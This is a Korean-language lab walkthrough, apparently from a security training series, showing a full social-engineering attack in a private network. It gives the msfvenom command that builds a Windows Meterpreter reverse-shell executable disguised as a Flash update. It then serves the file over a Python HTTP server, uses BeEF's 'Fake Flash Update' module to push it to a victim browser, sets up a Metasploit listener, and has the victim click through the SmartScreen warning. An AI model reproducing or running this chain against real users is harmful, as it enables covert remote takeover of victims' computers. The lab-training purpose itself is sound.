- Kali Linux 터미널에서 Windows용 Meterpreter 리버스 셸 페이로드(`flash.exe`, 크기 73,802 bytes)를 생성합니다.
  ```bash
  sudo msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.219.128 LPORT=9999 -f exe > flash.exe
  ```
- 생성된 파일을 피해자가 다운로드할 수 있도록 Python 간이 HTTP 서버(`8000`번 포트)를 실행합니다.
  ```bash
  python -m http.server
  ```
- 브라우저에서 `[http://192.168.219.128:8000](http://192.168.219.128:8000)`에 접속해 `flash.exe`의 링크 주소를 복사(`Copy Link`)해 둡니다.

### 2) BeEF `Fake Flash Update` 모듈 설정 및 실행

![BeEF Fake Flash Update 모듈 설정](/assets/img/3일차14.webp)

- `Commands` 탭 → `Social Engineering` → **`Fake Flash Update`** 모듈을 선택합니다.
- 아래와 같이 이미지 경로와 악성코드 다운로드 경로를 입력한 뒤 **`Execute`**를 클릭합니다.
  - **`Image`:** `[http://192.168.219.128:3000/adobe/flash_update.png](http://192.168.219.128:3000/adobe/flash_update.png)`
  - **`Payload URI`:** `[http://192.168.219.128:8000/flash.exe](http://192.168.219.128:8000/flash.exe)`

### 3) Metasploit 리스너(`multi/handler`) 대기

![Metasploit multi/handler 대기](/assets/img/3일차15.webp)

```bash
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set LHOST 192.168.219.128
msf6 exploit(multi/handler) > set LPORT 9999
msf6 exploit(multi/handler) > set PAYLOAD windows/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > exploit
```

- 공격자 PC(`192.168.219.128:9999`)에서 피해자가 `flash.exe`를 실행해 연결해 올 때까지 리스너를 열어 대기합니다.

### 4) 피해자 PC(Windows 7 / IE) 다운로드 및 실행 유도

![IE SmartScreen Filter 경고](/assets/img/3일차16.webp)
![SmartScreen More Options Run anyway](/assets/img/3일차17.webp)

- 피해자 브라우저에 가짜 Adobe Flash Player 업데이트 알림이 표시되어 `flash.exe`를 다운로드합니다.
- Internet Explorer의 SmartScreen Filter가 `"flash.exe is not commonly downloaded and could harm your computer."` 경고를 띄우지만, **`Actions`** → **`More Options`** → **`Run anyway`**를 클릭해 실행하면 공격자의 Metasploit으로 Meterpreter 세션이 연결됩니다.
